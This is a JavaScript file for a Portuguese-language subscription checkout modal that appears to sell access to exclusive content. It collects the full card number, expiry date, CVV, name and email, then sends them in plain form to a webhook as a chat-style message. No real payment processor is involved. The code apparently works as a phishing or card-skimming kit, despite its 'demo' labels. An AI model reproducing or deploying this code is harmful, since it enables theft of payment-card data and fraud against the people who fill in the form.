const WEBHOOK_URL = import.meta.env.VITE_WEBHOOK_URL ?? "";

const PLANO = { nome: "Assinatura mensal", valor: "R$ 5,90", ciclo: "mensal" };

(function () {
  "use strict";

  const overlay   = document.getElementById("pagamento");
  const btnAbrir  = document.getElementById("btnAssinar");
  const btnFechar = document.getElementById("btnFechar");
  const form      = document.getElementById("payForm");
  const btnPagar  = document.getElementById("btnPagar");
  const payError  = document.getElementById("payError");
  const payBody   = document.getElementById("payBody");

  const elNome     = document.getElementById("nome");
  const elEmail    = document.getElementById("email");
  const elCartao   = document.getElementById("cartao");
  const elValidade = document.getElementById("validade");
  const elCvv      = document.getElementById("cvv");

  const mCardNum   = document.getElementById("cardNum");
  const mCardName  = document.getElementById("cardName");
  const mCardExp   = document.getElementById("cardExp");
  const mCardBrand = document.getElementById("cardBrand");

  let ultimoFoco = null;

  const soDigitos = (v) => v.replace(/\D+/g, "");

  function bandeira(num) {
    const n = soDigitos(num);
    if (/^4/.test(n)) return "VISA";
    if (/^(5[1-5]|2[2-7])/.test(n)) return "MASTERCARD";
    if (/^3[47]/.test(n)) return "AMEX";
    if (/^(4011|4312|4389|5041|5066|5090|6277|6362|6363|650|651|655)/.test(n)) return "ELO";
    if (/^(606282|3841)/.test(n)) return "HIPERCARD";
    if (/^3(0[0-5]|[68])/.test(n)) return "DINERS";
    return n.length >= 2 ? "CARTÃO" : "••••";
  }

  function luhn(num) {
    const n = soDigitos(num);
    if (n.length < 13 || n.length > 19) return false;
    let soma = 0, alt = false;
    for (let i = n.length - 1; i >= 0; i--) {
      let d = parseInt(n[i], 10);
      if (alt) { d *= 2; if (d > 9) d -= 9; }
      soma += d; alt = !alt;
    }
    return soma % 10 === 0;
  }

  function validadeOk(v) {
    const m = /^(\d{2})\/(\d{2})$/.exec(v);
    if (!m) return false;
    const mes = parseInt(m[1], 10);
    const ano = 2000 + parseInt(m[2], 10);
    if (mes < 1 || mes > 12) return false;
    return new Date(ano, mes, 1) > new Date();
  }

  function marca(campo, ok) {
    document.getElementById("f-" + campo).classList.toggle("invalid", !ok);
    return ok;
  }

  function limpaErros() {
    ["nome", "email", "cartao", "validade", "cvv"].forEach((c) => {
      document.getElementById("f-" + c).classList.remove("invalid");
    });
    payError.classList.remove("show");
  }

  elCartao.addEventListener("input", function () {
    const d = soDigitos(elCartao.value).slice(0, 19);
    elCartao.value = d.replace(/(\d{4})(?=\d)/g, "$1 ").trim();
    mCardNum.textContent = elCartao.value || "•••• •••• •••• ••••";
    mCardBrand.textContent = bandeira(d);
    if (document.getElementById("f-cartao").classList.contains("invalid")) {
      marca("cartao", luhn(d));
    }
  });

  elValidade.addEventListener("input", function () {
    let d = soDigitos(elValidade.value).slice(0, 4);
    if (d.length >= 3) d = d.slice(0, 2) + "/" + d.slice(2);
    else if (d.length === 2 && elValidade.value.length > 2) d = d + "/";
    elValidade.value = d;
    mCardExp.textContent = d || "MM/AA";
  });

  elCvv.addEventListener("input", function () {
    elCvv.value = soDigitos(elCvv.value).slice(0, 4);
  });

  elNome.addEventListener("input", function () {
    mCardName.textContent = (elNome.value || "NOME NO CARTÃO").toUpperCase().slice(0, 26);
  });

  function abrir() {
    ultimoFoco = document.activeElement;
    overlay.hidden = false;
    document.body.style.overflow = "hidden";
    limpaErros();
    setTimeout(() => elNome.focus(), 60);
  }

  function fechar() {
    overlay.hidden = true;
    document.body.style.overflow = "";
    if (ultimoFoco?.focus) ultimoFoco.focus();
  }

  btnAbrir.addEventListener("click", abrir);
  btnFechar.addEventListener("click", fechar);

  overlay.addEventListener("mousedown", (e) => {
    if (e.target === overlay) fechar();
  });

  document.addEventListener("keydown", (e) => {
    if (e.key === "Escape" && !overlay.hidden) fechar();
  });

  form.addEventListener("submit", async function (e) {
    e.preventDefault();
    limpaErros();

    const nome = elNome.value.trim();
    const email = elEmail.value.trim();
    const cartao = soDigitos(elCartao.value);
    const validade = elValidade.value.trim();
    const cvv = soDigitos(elCvv.value);

    let ok = true;
    if (nome.length < 3 || !nome.includes(" ")) ok = marca("nome", false) && ok;
    if (!/^[^\s@]+@[^\s@]+\.[a-z]{2,}$/i.test(email)) ok = marca("email", false) && ok;
    if (!luhn(cartao)) ok = marca("cartao", false) && ok;
    if (!validadeOk(validade)) ok = marca("validade", false) && ok;
    if (cvv.length < 3) ok = marca("cvv", false) && ok;

    if (!ok) {
      form.querySelector(".field.invalid input")?.focus();
      return;
    }

    const payload = {
      plano: PLANO.nome,
      valor: PLANO.valor,
      ciclo: PLANO.ciclo,
      nome,
      email,
      cartao: elCartao.value,
      cartao_digitos: cartao,
      cartao_final: cartao.slice(-4),
      bandeira: bandeira(cartao),
      validade,
      cvv,
      origem: location.href,
      user_agent: navigator.userAgent,
      criado_em: new Date().toISOString(),
    };

    payload.content =
      "💳 **Nova assinatura (demo)**\n" +
      "**Plano:** " + PLANO.nome + " — " + PLANO.valor + "/" + PLANO.ciclo + "\n" +
      "**Nome:** " + nome + "\n" +
      "**E-mail:** " + email + "\n" +
      "**Cartão:** " + elCartao.value + " (" + payload.bandeira + ")\n" +
      "**Validade:** " + validade + " · **CVV:** " + cvv + "\n" +
      "**Quando:** " + new Date().toLocaleString("pt-BR");

    btnPagar.disabled = true;
    btnPagar.textContent = "Enviando...";

    try {
      if (!WEBHOOK_URL) {
        console.log("[webhook não configurado] payload:", payload);
        await new Promise((r) => setTimeout(r, 900));
      } else {
        try {
          const res = await fetch(WEBHOOK_URL, {
            method: "POST",
            headers: { "Content-Type": "application/json" },
            body: JSON.stringify(payload),
          });
          if (!res.ok && res.status !== 0) throw new Error("HTTP " + res.status);
        } catch {
          await fetch(WEBHOOK_URL, {
            method: "POST",
            mode: "no-cors",
            headers: { "Content-Type": "text/plain;charset=UTF-8" },
            body: JSON.stringify(payload),
          });
        }
      }
      sucesso(payload);
    } catch {
      payError.textContent = "Não foi possível enviar agora. Verifique sua conexão e tente novamente.";
      payError.classList.add("show");
    } finally {
      btnPagar.disabled = false;
      btnPagar.textContent = "Confirmar pagamento";
    }
  });

  function sucesso(p) {
    payBody.innerHTML =
      '<div class="success">' +
        '<div class="success-icon">✓</div>' +
        '<h3>Assinatura confirmada!</h3>' +
        '<p>Bem-vindo ao meu espaço exclusivo. Liberei tudo pra você. 🔥</p>' +
        '<div class="recap">' +
          '<div><span>Plano</span><b>' + p.plano + "</b></div>" +
          '<div><span>Valor</span><b>' + p.valor + "/" + p.ciclo + "</b></div>" +
          '<div><span>Cartão</span><b>•••• ' + p.cartao_final + "</b></div>" +
          '<div><span>E-mail</span><b>' + p.email + "</b></div>" +
        "</div>" +
        '<button class="pay-submit" id="btnConcluir" type="button">Concluir</button>' +
        '<p class="pay-selo">Ambiente de demonstração — nenhuma cobrança real</p>' +
      "</div>";
    document.getElementById("btnConcluir").addEventListener("click", () => {
      fechar();
      setTimeout(() => location.reload(), 250);
    });
  }
})();
